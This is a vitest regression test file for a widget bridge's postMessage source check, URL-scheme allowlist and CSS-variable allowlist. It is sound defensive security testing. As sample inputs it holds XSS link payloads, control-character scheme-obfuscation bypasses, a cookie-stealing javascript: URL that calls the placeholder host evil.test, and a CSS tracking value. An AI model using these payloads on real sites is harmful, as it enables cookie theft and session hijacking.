// Regression tests for two bridge.js gaps found in security review (ADR-0037
// widgets): the postMessage listener accepted a message from any window that
// got a handle to the widget's iframe (not just the real host), and
// openLink() forwarded any URL scheme — including "javascript:"/"data:" —
// straight to window.open()/ui/open-link without checking it, unlike
// markdown.js's link renderer which already allowlists schemes.
import { describe, expect, it } from "vitest";
import { applyHostContext, INITIALIZE_PARAMS, isSafeLinkUrl, isTrustedMessageSource } from "../src/widgets/bridge.js";

describe("isTrustedMessageSource — postMessage origin handling", () => {
  const parent = { name: "real-host-frame" };
  const attacker = { name: "some-other-frame-with-a-handle-to-us" };

  it("trusts a message whose source is the frame we did the handshake with", () => {
    expect(isTrustedMessageSource(parent, parent)).toBe(true);
  });

  it("rejects a message from any other window, even with a valid jsonrpc envelope", () => {
    expect(isTrustedMessageSource(attacker, parent)).toBe(false);
  });

  it("rejects a message with no source at all", () => {
    expect(isTrustedMessageSource(null, parent)).toBe(false);
    expect(isTrustedMessageSource(undefined, parent)).toBe(false);
  });
});

describe("isSafeLinkUrl — openLink scheme allowlist", () => {
  it("allows http, https and mailto", () => {
    expect(isSafeLinkUrl("https://example.test/assignment/1")).toBe(true);
    expect(isSafeLinkUrl("http://example.test")).toBe(true);
    expect(isSafeLinkUrl("mailto:staff@example.test")).toBe(true);
  });

  it("allows relative and anchor URLs", () => {
    expect(isSafeLinkUrl("/course/1")).toBe(true);
    expect(isSafeLinkUrl("#section")).toBe(true);
    expect(isSafeLinkUrl("")).toBe(true);
  });

  it("rejects javascript:, data: and vbscript: URLs, including with mixed case or leading whitespace", () => {
    expect(isSafeLinkUrl("javascript:alert(document.cookie)")).toBe(false);
    expect(isSafeLinkUrl("  JavaScript:alert(1)")).toBe(false);
    expect(isSafeLinkUrl("data:text/html,<script>alert(1)</script>")).toBe(false);
    expect(isSafeLinkUrl("vbscript:msgbox(1)")).toBe(false);
  });

  it("rejects a malicious item URL as ingested from an untrusted source (Ed/Gmail/Canvas item.url)", () => {
    // The one real call site (course-view.html) hands bridge.openLink() a
    // course/item url straight from door tool structuredContent — data that
    // ultimately traces back to a third-party plugin, not something unicorn
    // controls the shape of.
    const maliciousItemUrl = "javascript:fetch('https://evil.test/steal?c='+document.cookie)";
    expect(isSafeLinkUrl(maliciousItemUrl)).toBe(false);
  });

  it("rejects C0/DEL control-character and whitespace scheme-obfuscation bypasses", () => {
    expect(isSafeLinkUrl("java\tscript:alert(1)")).toBe(false);
    expect(isSafeLinkUrl("\u0001javascript:alert(1)")).toBe(false);
    expect(isSafeLinkUrl("java\nscript:alert(1)")).toBe(false);
    expect(isSafeLinkUrl("java\rscript:alert(1)")).toBe(false);
    expect(isSafeLinkUrl("java script:alert(1)")).toBe(false);
    expect(isSafeLinkUrl("\u007fjavascript:alert(1)")).toBe(false);
    expect(isSafeLinkUrl("https://example.test/\u0000evil")).toBe(false);
  });
});

describe("applyHostContext", () => {
  function mockDoc() {
    const props = new Map<string, string>();
    return {
      props,
      doc: {
        documentElement: {
          dataset: {} as Record<string, string | undefined>,
          style: {
            colorScheme: "",
            setProperty(name: string, value: string) {
              props.set(name, value);
            },
          },
        },
      },
    };
  }

  it("applies theme, colorScheme, allowlisted CSS variables, and safeAreaInsets", () => {
    const { doc, props } = mockDoc();
    applyHostContext(
      {
        theme: "dark",
        styles: {
          variables: {
            "--color-background-primary": "#111218",
            "--color-accent": "#7c7cf2",
            "--font-sans": "Inter, sans-serif",
            "--evil-var": "#000",
            "--color-text-primary": "red; position:fixed",
            "--color-border-primary": "url(https://evil.test/track)",
          },
        },
        safeAreaInsets: { top: 12, right: 0, bottom: 24, left: -5 },
      },
      doc,
    );

    expect(doc.documentElement.dataset.theme).toBe("dark");
    expect(doc.documentElement.style.colorScheme).toBe("dark");
    expect(props.get("--color-background-primary")).toBe("#111218");
    expect(props.get("--color-accent")).toBe("#7c7cf2");
    expect(props.get("--font-sans")).toBe("Inter, sans-serif");
    expect(props.has("--evil-var")).toBe(false);
    expect(props.has("--color-text-primary")).toBe(false);
    expect(props.has("--color-border-primary")).toBe(false);
    expect(props.get("--u-safe-top")).toBe("12px");
    expect(props.get("--u-safe-right")).toBe("0px");
    expect(props.get("--u-safe-bottom")).toBe("24px");
    expect(props.has("--u-safe-left")).toBe(false);
  });
});

describe("sendMessage & sendPrompt — MCP Apps ui/message schema & error handling", () => {
  it("handles same-id host requests during initialization and reports ui/message failures", async () => {
    const fs = await import("node:fs");
    const urlMod = await import("node:url");
    const vm = await import("node:vm");
    const raw = fs.readFileSync(urlMod.fileURLToPath(new URL("../src/widgets/bridge.js", import.meta.url).href), "utf8").replace(/^export\s+/gm, "");
    const posted: Array<{ jsonrpc: string; id?: number; method?: string; params?: Record<string, unknown> }> = [];
    const listeners = new Map<string, Array<(ev: unknown) => void>>();
    const parentWin = {
      postMessage(msg: { jsonrpc: string; id?: number; method?: string; params?: Record<string, unknown> }) {
        posted.push(msg);
        if (msg.method === "ui/message" && msg.id !== undefined) {
          queueMicrotask(() => {
            for (const fn of listeners.get("message") ?? []) {
              fn({ source: parentWin, data: { jsonrpc: "2.0", id: msg.id, result: { isError: true } } });
            }
          });
        }
      },
    };
    const fakeWin: Record<string, unknown> = {
      parent: parentWin,
      addEventListener(type: string, fn: (ev: unknown) => void) {
        listeners.set(type, [...(listeners.get(type) ?? []), fn]);
      },
      removeEventListener() {},
      setTimeout,
      clearTimeout,
    };
    const fakeDoc = {
      documentElement: { dataset: {}, style: { colorScheme: "", setProperty() {} } },
      body: { contains: () => false, appendChild() {} },
      createElement: () => ({ id: "", className: "", textContent: "", setAttribute() {} }),
      getElementById: () => null,
    };
    vm.runInNewContext(raw, {
      window: fakeWin,
      document: fakeDoc,
      setTimeout,
      clearTimeout,
      URL,
      Map,
      WeakMap,
      Set,
      Promise,
    });
    const b = (fakeWin.Unicorn as { bridge: { init(): Promise<void>; sendPrompt(btn: unknown, text: string): Promise<void> } }).bridge;
    const init = b.init();
    const first = posted[0]!;
    expect(first).toMatchObject({ method: "ui/initialize", params: INITIALIZE_PARAMS });
    const receive = (message: Record<string, unknown>) => {
      for (const fn of listeners.get("message") ?? []) {
        fn({ source: parentWin, data: { jsonrpc: "2.0", id: first.id, ...message } });
      }
    };
    receive({ method: "ping" });
    expect(posted[1]).toEqual({ jsonrpc: "2.0", id: first.id, result: {} });
    receive({ result: { hostCapabilities: { message: {} } } });
    await init;
    expect(posted[2]?.method).toBe("ui/notifications/initialized");
    const btn = {
      dataset: {} as Record<string, string>,
      disabled: false,
      textContent: "Discuss this",
      setAttribute() {},
      removeAttribute() {},
    };
    await b.sendPrompt(btn, "Tell me more");
    const msgReq = posted.find((m) => m.method === "ui/message");
    expect(msgReq?.params).toEqual({ role: "user", content: [{ type: "text", text: "Tell me more" }] });
    expect(btn.textContent).toBe("Failed — retry");
    expect(btn.disabled).toBe(false);
    receive({ method: "ui/resource-teardown" });
    expect(posted.at(-1)).toEqual({ jsonrpc: "2.0", id: first.id, result: {} });
  });
});

describe("INITIALIZE_PARAMS — ui/initialize request", () => {
  // Claude checks this request against the MCP Apps schema, which requires appInfo.
  // With clientInfo instead, every widget showed "There was a problem displaying content".
  it("names the view with appInfo, as the MCP Apps spec requires", () => {
    expect(INITIALIZE_PARAMS.appInfo).toEqual({ name: "unicorn-widget", version: expect.any(String) });
    expect(INITIALIZE_PARAMS).not.toHaveProperty("clientInfo");
    expect(INITIALIZE_PARAMS.appCapabilities).toEqual({});
    expect(INITIALIZE_PARAMS.protocolVersion).toBe("2026-01-26");
  });
});
